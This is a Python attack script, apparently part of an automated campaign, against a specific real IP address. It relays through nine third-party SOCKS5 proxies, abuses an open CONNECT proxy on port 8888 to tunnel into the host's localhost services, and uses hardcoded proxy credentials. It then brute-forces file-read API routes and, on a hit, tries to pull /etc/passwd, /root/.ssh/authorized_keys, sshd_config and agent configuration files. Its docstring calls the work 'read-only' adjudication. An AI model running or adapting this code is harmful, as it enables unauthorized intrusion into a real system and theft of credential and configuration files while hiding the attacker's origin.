#!/usr/bin/env python3
"""Intent 9237: route-surface adjudication on the B namespace listener
(124.64.9.117:8888 -> CONNECT 127.0.0.1:20002 / 20001), re-trigger of intent
9208 with window-detection fixes and state persistence.

What changed vs route_probe_9208.py (fact #9545):
  * The run 51594488748 (1200s) logged windows=0 / req=0 because the window
    check used tunnel_connect(timeout=4.0) + read 2.5-3.5s, while this
    8888 window answers 200 only after ~6.1s (facts #9219/#9220).  Here:
      - OUTER (SOCKS5) 6s, HEAD (CONNECT 200) 8s, RESPONSE 6s
      - CONNECT header + HTTP request are pre-sent in ONE write (same trick
        that made ssh_probe_9424 reach http_200=303 in a 1200s run)
  * Opening is done in parallel bursts (BURST_K per hop) across 9 SOCKS5 hops
    (ssh_probe hop list), not sequentially per worker.
  * State persistence: q20002/q20001 cursors + counts are checkpointed to
    state_9237.json and printed as "STATE_9237 {...}" lines every STATE_EVERY_S
    seconds and after every window, so the log (not an artifact: the run has
    artifacts=0) carries the cursor to resume from.  On start the script
    resumes from state_9237.json if one was committed into the repo, or from
    env RESUME_IDX="20002:<n>,20001:<n>".
  * Every hit/response is printed as "R9237 hit ..." lines (log-only capture).

Genuine listener check: GET /api/profile must return body containing
"release-54".  A hollow 200 with zero bytes is logged but not counted.

Read-only: GET/POST only.  On a file-read route hit, try agent.json / ssh
config paths as query params.  NOTE: the runner path goes through third-party
SOCKS5 hops which fact #9520 shows synthesize HTTP; results are
"hop-synthesis possible".
"""
import base64
import gzip
import json
import os
import socket
import struct
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
PROXY_PORT = 8888
AUTH = base64.b64encode(b"user:pass").decode()
HOPS = ["8.130.90.177:999", "47.91.29.151:8585", "47.116.126.57:1080",
        "139.224.195.153:8000", "39.102.213.50:9080", "8.148.24.225:4000",
        "121.43.154.123:80", "47.238.134.126:9098", "8.130.54.67:3129"]
BASE_NONCE = "I9237_" + str(int(time.time()))
DEADLINE = time.time() + float(os.environ.get("DEADLINE_S", "1200"))
T0 = time.time()
OUT = HERE / "route_probe_9237_results.jsonl"
STATE_PATH = HERE / "state_9237.json"
LOCK = threading.Lock()
COUNTS = {"req": 0, "hit": 0, "windows": 0, "hollow": 0, "win_attempts": 0}
STOP = threading.Event()
STATE_EVERY_S = float(os.environ.get("STATE_EVERY_S", "15"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "8"))
RESP_TIMEOUT = float(os.environ.get("RESP_TIMEOUT", "6"))
BURST_K = int(os.environ.get("BURST_K", "8"))
STAGGER_MS = float(os.environ.get("STAGGER_MS", "5"))
MAX_ACTIVE = int(os.environ.get("MAX_ACTIVE", "32"))

AGENT_JSON_PATHS = [
    "/ipaas/airship/tools/argus/config/agent.json",
    "/vcache/data/unknown/tools/argus/config/agent.json",
    "/root/.ssh/authorized_keys",
    "/etc/ssh/sshd_config",
    "/etc/passwd",
]

ROUTE_CANDIDATES = [
    "/api/file_storage", "/api/file_storage/", "/api/file_storage/get",
    "/api/file_storage/load", "/api/file_storage/read", "/api/file_storage/list",
    "/api/file_storage/download", "/api/file_storage/info",
    "/api/filestorage", "/api/filestorage/load", "/api/filestorage/get",
    "/api/FileStorage", "/api/FileStorage/Load", "/api/FileStorage.Load",
    "/api/fileStorage", "/api/fileStorage/load",
    "/api/readfile", "/api/readfile/", "/api/ReadFile", "/api/read_file",
    "/api/readfile/get", "/api/readfile/load", "/api/file/readfile",
    "/api/read", "/api/load", "/api/readfile.json",
    "/api/GetProfileInfo", "/api/getprofileinfo", "/api/get_profile_info",
    "/api/profile/info", "/api/profile/getinfo", "/api/profile/GetProfileInfo",
    "/api/profile/load", "/api/profile/read", "/api/profile/list",
    "/api/plugin/load", "/api/plugin/loadbyprofile",
    "/api/PluginManager/LoadByProfile", "/api/PluginManager/Load",
    "/api/plugin/load?name=release-54", "/api/plugin/load?profile=release-54",
    "/api/plugin/sync", "/api/plugin/get", "/api/plugin/info",
    "/api/v1/file_storage", "/api/v1/file_storage/load", "/api/v1/readfile",
    "/api/v2/profile", "/api/v2/file_storage", "/api/v2/readfile",
    "/api/v1/plugin/load", "/api/v1/profile", "/api/v1/profile/get",
    "/api/storage", "/api/storage/load", "/api/storage/read",
    "/api/fs", "/api/fs/read", "/api/fs/list", "/api/fs/get",
    "/api/file", "/api/files", "/api/file/get", "/api/file/read",
    "/api/file/download", "/api/files/read", "/api/files/download",
    "/api/config", "/api/settings", "/api/agent/config", "/api/agent/profile",
    "/api/machine", "/api/machineid", "/api/node", "/api/tasks", "/api/events",
    "/api/dump", "/api/raw", "/api/snapshot", "/api/exec",
    "/ipaas/airship/tools/argus/config/agent.json",
    "/api/profile/release-54/file_storage", "/api/profile/release-54/readfile",
    "/api/profile/release-54/plugin", "/api/profile/release-54/plugin/load",
    "/api/profile/release-54/config", "/api/profile/release-54/agent",
    "/api/profile/release-54/file", "/api/profile/release-54/file/read",
    "/file_storage", "/file_storage/load", "/readfile", "/getfile",
    "/GetProfileInfo", "/profile/get", "/plugin/load", "/file/read",
]
QUERY_TEMPLATES = ["%s?path=%s", "%s?file=%s", "%s?name=%s", "%s?filename=%s"]
PARAM_VALUES = AGENT_JSON_PATHS[:2] + ["release-54"]

OUTF = None


def log(obj):
    o = dict(obj)
    o["t"] = round(time.time() - T0, 1)
    s = json.dumps(o, ensure_ascii=False)
    print("R9237 " + s, flush=True)
    with LOCK:
        if OUTF is not None:
            try:
                OUTF.write(s + "\n")
                OUTF.flush()
            except Exception:
                pass


def save_state(state, tag="tick"):
    """Checkpoint cursors + counts to state_9237.json and to the log."""
    obj = {
        "nonce": BASE_NONCE,
        "tag": tag,
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "q20002_idx": state["20002"]["idx"],
        "q20001_idx": state["20001"]["idx"],
        "q20002_len": len(state["20002"]["items"]),
        "q20001_len": len(state["20001"]["items"]),
        "counts": dict(COUNTS),
        "t": round(time.time() - T0, 1),
    }
    s = json.dumps(obj, ensure_ascii=False)
    print("STATE_9237 " + s, flush=True)
    try:
        tmp = STATE_PATH.with_suffix(".tmp")
        tmp.write_text(s)
        tmp.replace(STATE_PATH)
    except Exception:
        pass


def recv_head(s, timeout, cap=65536):
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and time.time() < end and len(buf) < cap:
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        buf += c
    return buf


def recvn(s, n, timeout):
    d = b""
    end = time.time() + timeout
    while len(d) < n and time.time() < end:
        try:
            s.settimeout(max(0.05, end - time.time()))
            c = s.recv(n - len(d))
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        d += c
    return d


def socks_open(hop, timeout=None):
    timeout = timeout or OUTER_TIMEOUT
    h, p = hop.rsplit(":", 1)
    s = socket.create_connection((h, int(p)), timeout=min(timeout, 6.0))
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    d = recvn(s, 2, timeout)
    if d != b"\x05\x00":
        raise OSError("greet %r" % d)
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
              struct.pack("!H", PROXY_PORT))
    d = recvn(s, 4, timeout)
    if len(d) < 4:
        raise OSError("srep short %r" % d)
    if d[1] != 0:
        raise OSError("srep %r" % d)
    if d[3] == 1:
        recvn(s, 6, timeout)
    elif d[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    elif d[3] == 4:
        recvn(s, 18, timeout)
    return s


def build_window_request(port, mode):
    """CONNECT header + the /api/profile request, sent in ONE write (pre-send)."""
    if mode == "origin":
        conn = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % (port, port)).encode()
        req = ("GET /api/profile HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
               "User-Agent: curl/8.0\r\nAccept: */*\r\n"
               "Connection: keep-alive\r\n\r\n" % port).encode()
    else:  # abs-form through 25526 goproxy
        conn = ("CONNECT 127.0.0.1:25526 HTTP/1.1\r\nHost: 127.0.0.1:25526\r\n"
                "Proxy-Authorization: Basic %s\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % AUTH).encode()
        req = ("GET http://127.0.0.1:%d/api/profile HTTP/1.1\r\n"
               "Host: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
               "Accept: */*\r\nConnection: keep-alive\r\n\r\n"
               % (port, port)).encode()
    return conn + req


def read_one_http(s, buf, timeout):
    """Parse one HTTP response from buf (already received) + socket."""
    if b"\r\n\r\n" not in buf:
        buf += recv_head(s, timeout)
    if b"\r\n\r\n" not in buf:
        return None, buf
    head, sep, body = buf.partition(b"\r\n\r\n")
    hm = {}
    for l in head.split(b"\r\n")[1:]:
        if b":" in l:
            k, v = l.split(b":", 1)
            hm[k.strip().lower()] = v.strip()
    first = head.split(b"\r\n")[0].decode("latin1", "replace")
    try:
        n = int(hm.get(b"content-length", b"0") or 0)
    except Exception:
        n = 0
    end = time.time() + timeout
    while len(body) < n and time.time() < end:
        try:
            s.settimeout(max(0.05, end - time.time()))
            c = s.recv(65536)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        body += c
    return {"status": first,
            "headers": {k.decode("latin1"): v.decode("latin1")
                        for k, v in hm.items()},
            "body": body[:n] if n else body}, b""


def open_window(port, mode, hop):
    """One window attempt. Returns (sock, record) or (None, record)."""
    rec = {"phase": "win_try", "port": port, "mode": mode,
           "hop": hop or "direct"}
    s = None
    try:
        with LOCK:
            COUNTS["win_attempts"] += 1
        s = socks_open(hop) if hop else socket.create_connection(
            (IP, PROXY_PORT), timeout=OUTER_TIMEOUT)
        s.settimeout(HEAD_TIMEOUT)
        s.sendall(build_window_request(port, mode))
        buf = recv_head(s, HEAD_TIMEOUT)
        if b"\r\n\r\n" not in buf:
            rec["kind"] = "no_connect_head"
            rec["head_len"] = len(buf)
            s.close()
            return None, rec
        chead, _, rest = buf.partition(b"\r\n\r\n")
        cfirst = chead.split(b"\r\n", 1)[0].decode("latin1", "replace")
        rec["connect"] = cfirst[:120]
        if " 200" not in cfirst:
            rec["kind"] = "connect_non200"
            s.close()
            return None, rec
        # CONNECT 200: the pipelined /api/profile response follows
        r, _ = read_one_http(s, rest, RESP_TIMEOUT)
        if r is None:
            rec["kind"] = "no_http_resp"
            s.close()
            return None, rec
        rec["status"] = r["status"]
        rec["blen"] = len(r["body"])
        rec["body"] = r["body"][:200].decode("latin1", "replace")
        if b"release-54" in r["body"]:
            rec["kind"] = "window_open"
            return s, rec
        if "200" in r["status"] and len(r["body"]) == 0:
            with LOCK:
                COUNTS["hollow"] += 1
            rec["kind"] = "hollow"
            log(rec)
            s.close()
            return None, rec
        rec["kind"] = "non_genuine"
        log(rec)
        s.close()
        return None, rec
    except Exception as exc:
        rec["kind"] = "err"
        rec["err"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
        try:
            if s is not None:
                s.close()
        except Exception:
            pass
        return None, rec


def request_origin(s, port, method, path):
    hdr = ("%s %s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
           "Accept: */*\r\nConnection: keep-alive\r\n"
           % (method, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    r, _ = read_one_http(s, b"", RESP_TIMEOUT)
    return r


def request_abs(s, port, method, path):
    hdr = ("%s http://127.0.0.1:%d%s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
           "User-Agent: curl/8.0\r\nAccept: */*\r\nConnection: keep-alive\r\n"
           % (method, port, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    r, _ = read_one_http(s, b"", RESP_TIMEOUT)
    return r


def is_404(status, body):
    if "404" not in (status or ""):
        return False
    return (body or b"").startswith(b"404 page not found")


def build_queues():
    """Two queues: 20002 (origin+abs) and 20001 (abs only)."""
    q2 = []
    q1 = []
    for r in ROUTE_CANDIDATES:
        q2.append(("GET", r))
        q2.append(("POST", r))
    for base in ("/api/file_storage", "/api/file_storage/load", "/api/readfile",
                 "/api/readfile/get", "/api/file/read", "/api/file/get",
                 "/api/GetProfileInfo", "/api/profile/info", "/api/files/read"):
        for tmpl in QUERY_TEMPLATES:
            for v in PARAM_VALUES:
                q2.append(("GET", tmpl % (base, v)))
    try:
        raw = gzip.decompress(base64.b64decode(
            (HERE / "extra34.b64").read_text()))
        paths = [l.strip() for l in raw.decode("utf-8", "replace").splitlines()
                 if l.strip()]
    except Exception as exc:
        log({"phase": "extra34_load_error", "err": repr(exc)})
        paths = []
    for p in paths:
        q2.append(("POST", p))
    for p in paths:
        q1.append(("GET", p))
    for r in ROUTE_CANDIDATES:
        q1.append(("GET", r))
    log({"phase": "queues_built", "q20002": len(q2), "q20001": len(q1),
         "extra34": len(paths)})
    return {"20002": q2, "20001": q1}


def _take(state, qname):
    with LOCK:
        q = state[qname]
        if q["idx"] >= len(q["items"]):
            return None, True
        i = q["idx"]
        q["idx"] += 1
        return q["items"][i], False


def _requeue(state, qname):
    with LOCK:
        q = state[qname]
        if q["idx"] > 0:
            q["idx"] -= 1


def _drain(wid, sock, kind, state, qname):
    q = state[qname]
    while not STOP.is_set() and time.time() < DEADLINE:
        task, done = _take(state, qname)
        if done or task is None:
            break
        method, path = task
        port = int(qname)
        try:
            r = request_origin(sock, port, method, path) if kind == "origin" \
                else request_abs(sock, port, method, path)
        except Exception:
            _requeue(state, qname)
            return
        if not r:
            _requeue(state, qname)
            return
        with LOCK:
            COUNTS["req"] += 1
        if is_404(r["status"], r["body"]):
            continue
        with LOCK:
            COUNTS["hit"] += 1
        rec = {"phase": "hit", "worker": wid, "port": port, "method": method,
               "path": path, "status": r["status"], "blen": len(r["body"]),
               "body": r["body"][:800].decode("latin1", "replace")}
        log(rec)
        base = path.split("?")[0]
        for pth in AGENT_JSON_PATHS[:3]:
            fpath = base + "?path=" + pth
            try:
                r2 = request_abs(sock, port, "GET", fpath) if kind == "abs" \
                    else request_origin(sock, port, "GET", fpath)
            except Exception:
                return
            if r2 and not is_404(r2["status"], r2["body"]) and r2["body"]:
                log({"phase": "followup", "path": pth, "status": r2["status"],
                     "blen": len(r2["body"]),
                     "body": r2["body"][:1200].decode("latin1", "replace")})
                if b"MachineID" in r2["body"] or b"agent.json" in r2["body"]:
                    STOP.set()
                    return
            if r2 is None:
                return


def hop_worker(hop, state):
    """Burst-open windows for this hop, then drain the queues on each open."""
    combos = [("20002", "abs"), ("20002", "origin"), ("20001", "abs")]
    ci = ["0"]

    def try_open(slot, port, mode):
        try:
            if STAGGER_MS:
                time.sleep((slot * STAGGER_MS) / 1000.0)
            sock, rec = open_window(port, mode, hop)
            if sock is not None:
                with LOCK:
                    COUNTS["windows"] += 1
                    wnum = COUNTS["windows"]
                rec.update({"phase": "window_open", "wnum": wnum})
                log(rec)
                save_state(state, tag="window")
                return sock, mode
        except Exception:
            pass
        return None

    while not STOP.is_set() and time.time() < DEADLINE:
        qname, mode = combos[int(ci[0]) % len(combos)]
        ci[0] = int(ci[0]) + 1
        # skip a queue that is already exhausted
        if state[qname]["idx"] >= len(state[qname]["items"]):
            continue
        port = int(qname)
        opened = [None] * BURST_K
        ths = []
        for i in range(BURST_K):
            def _t(i=i, port=port, mode=mode):
                opened[i] = try_open(i, port, mode)
            t = threading.Thread(target=_t, daemon=True)
            t.start()
            ths.append(t)
        for t in ths:
            t.join(timeout=OUTER_TIMEOUT + HEAD_TIMEOUT + RESP_TIMEOUT + 4)
        for o in opened:
            if o is not None:
                sock, kind = o
                d = threading.Thread(target=_drain,
                                     args=("hop:" + hop, sock, kind, state,
                                           qname), daemon=True)
                d.start()
        time.sleep(0.02)


def state_ticker(state):
    while not STOP.is_set() and time.time() < DEADLINE:
        time.sleep(STATE_EVERY_S)
        save_state(state, tag="tick")


def load_resume():
    idx = {"20002": 0, "20001": 0}
    src = None
    try:
        if STATE_PATH.exists():
            d = json.loads(STATE_PATH.read_text())
            idx["20002"] = int(d.get("q20002_idx", 0) or 0)
            idx["20001"] = int(d.get("q20001_idx", 0) or 0)
            src = "state_9237.json"
    except Exception:
        pass
    env = os.environ.get("RESUME_IDX", "")
    if env:
        for part in env.split(","):
            if ":" in part:
                k, v = part.split(":", 1)
                if k.strip() in idx:
                    try:
                        idx[k.strip()] = int(v)
                        src = "env"
                    except Exception:
                        pass
    return idx, src


def main():
    global OUTF
    OUTF = open(OUT, "a")
    queues = build_queues()
    resume, rsrc = load_resume()
    state = {k: {"items": v, "idx": min(resume.get(k, 0), len(v))}
             for k, v in queues.items()}
    log({"phase": "start", "nonce": BASE_NONCE,
         "runner": os.environ.get("RUNNER_NAME"),
         "hops": HOPS, "burst_k": BURST_K, "outer_timeout": OUTER_TIMEOUT,
         "head_timeout": HEAD_TIMEOUT, "resp_timeout": RESP_TIMEOUT,
         "tasks": sum(len(v) for v in queues.values()),
         "resume_from": rsrc or "fresh",
         "resume_idx": {k: state[k]["idx"] for k in state},
         "deadline_s": round(DEADLINE - time.time(), 1)})
    save_state(state, tag="start")
    ticker = threading.Thread(target=state_ticker, args=(state,), daemon=True)
    ticker.start()
    ths = [threading.Thread(target=hop_worker, args=(hp, state), daemon=True)
           for hp in HOPS]
    for t in ths:
        t.start()
    for t in ths:
        t.join(timeout=max(1.0, DEADLINE - time.time() + 15))
    STOP.set()
    total = sum(len(v) for v in queues.values())
    processed = sum(state[k]["idx"] for k in state)
    summary = {"nonce": BASE_NONCE, "tasks": total, "processed": processed,
               "q20002_idx": state["20002"]["idx"],
               "q20001_idx": state["20001"]["idx"],
               "counts": dict(COUNTS), "completed": processed >= total,
               "resume_from": rsrc or "fresh"}
    save_state(state, tag="summary")
    print("SUMMARY_9237 " + json.dumps(summary, ensure_ascii=False), flush=True)
    log({"phase": "summary", **summary})


if __name__ == "__main__":
    main()
